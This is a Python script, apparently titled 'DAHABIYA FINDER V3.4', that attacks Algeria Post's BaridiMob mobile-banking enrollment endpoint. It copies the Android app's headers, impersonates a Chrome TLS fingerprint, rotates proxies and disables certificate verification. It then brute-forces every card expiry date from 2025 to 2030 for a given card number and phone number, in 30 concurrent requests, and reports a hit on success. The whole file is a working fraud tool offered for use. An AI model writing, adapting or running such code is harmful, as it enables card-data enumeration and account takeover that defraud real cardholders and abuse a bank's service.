import asyncio, json, random, time, sys, os, platform, warnings
from curl_cffi.requests import AsyncSession

if platform.system() == 'Windows':
    asyncio.set_event_loop_policy(asyncio.WindowsProactorEventLoopPolicy())

# Perfect Mirror: Sync with successful native sessions
DEFAULT_HEADERS = {
    'Accept': 'application/json, application/*+json',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Spec-Revision': '29200428', 
    'Platform': 'android',
    'Accept-Language': 'fr-FR,en-US;q=0.9',
    'Host': 'baridimob.poste.dz',
    'Connection': 'Keep-Alive',
    'Accept-Encoding': 'identity',
    'X-Requested-With': 'dz.poste.baridimob',
}

BASE_URL = "https://baridimob.poste.dz"
URL_DASHBOARD = f"{BASE_URL}/mobilebank/service/enrollment/nextStep"

def generate_stamp():
    import hashlib
    seed = f"{time.time()}{random.random()}"
    return hashlib.sha512(seed.encode()).hexdigest()

class VerticalScanner:
    def __init__(self, card):
        self.card = card
        self.found = False
        self.attempts = 0
        self.start_time = time.time()

    async def check_single_expiry(self, phone, expiry, sem, proxy=None):
        if self.found: return
        async with sem:
            proxy_url = f"http://{proxy}" if proxy else None
            async with AsyncSession(impersonate="chrome120", proxies={"http": proxy_url, "https": proxy_url}, verify=False, timeout=20) as session:
                try:
                    # 1. Step: Active Session Handshake (Strict Model Fetching)
                    mb_model = None
                    resp_init = await session.get(URL_DASHBOARD, headers=DEFAULT_HEADERS)
                    if resp_init.status_code == 200:
                        try:
                            data = resp_init.json()
                            for inp in data.get('step', {}).get('inputs', []):
                                if inp.get('id') == 'mb_model':
                                    mb_model = inp.get('value')
                                    break
                        except: pass
                    
                    if not mb_model:
                        # Fallback POST
                        init_payload = {"language": "en", "locale": "en", "stamp": generate_stamp()}
                        resp_post = await session.post(URL_DASHBOARD, data=init_payload, headers=DEFAULT_HEADERS)
                        if resp_post.status_code == 200:
                            try:
                                data = resp_post.json()
                                for inp in data.get('step', {}).get('inputs', []):
                                    if inp.get('id') == 'mb_model':
                                        mb_model = inp.get('value')
                                        break
                            except: pass
                    
                    if not mb_model: 
                        return # Strictly skip attempts with fake models

                    # 2. Step: Verification (Mirroring the working POST)
                    payload = {
                        "language": "en", 
                        "locale": "en", 
                        "timeZone": "GMT+02:00",
                        "param.ext_phone": f"{phone[:4]} {phone[4:]}",
                        "param.ext_cardNumber": self.card,
                        "param.ext_cardExpiryDate": expiry,
                        "param.mb_model": mb_model,
                        "localeSource": "failed", 
                        "stamp": generate_stamp()
                    }
                    
                    resp = await session.post(URL_DASHBOARD, data=payload, headers=DEFAULT_HEADERS)
                    self.attempts += 1
                    
                    if resp.status_code == 200:
                        res = resp.json().get('result')
                        if self.attempts % 2 == 0:
                            print(f"[*] APEX-SCAN: {phone}/{expiry} | Res: {res}   ", end="\r", flush=True)

                        if res == 0:
                            self.found = True
                            print(f"\n\n🎯 SUCCESS! {self.card} | {phone} | {expiry}\n")
                            return
                except: pass

async def main():
    if len(sys.argv) < 3: return
    card, mask = sys.argv[1], sys.argv[2]
    
    proxies = []
    if os.path.exists("proxies.txt"):
        with open("proxies.txt", "r") as f:
            proxies = [l.strip() for l in f if l.strip() and not l.startswith("#")]
    
    scanner = VerticalScanner(card)
    years = ["25", "26", "27", "28", "29", "30"]
    months = [f"{m:02d}" for m in range(1, 13)]
    expiries = [f"{m}/{y}" for y in years for m in months]
    
    print(f"\n[*] DAHABIYA FINDER V3.4 FINAL (Strict)")
    print(f"[*] Target: {mask} | Expiries: {len(expiries)} | Proxies: {len(proxies)}")
    
    sem = asyncio.Semaphore(30) 
    tasks = [scanner.check_single_expiry(mask, exp, sem, random.choice(proxies) if proxies else None) for exp in expiries]
    await asyncio.gather(*tasks)

if __name__ == "__main__":
    asyncio.run(main())
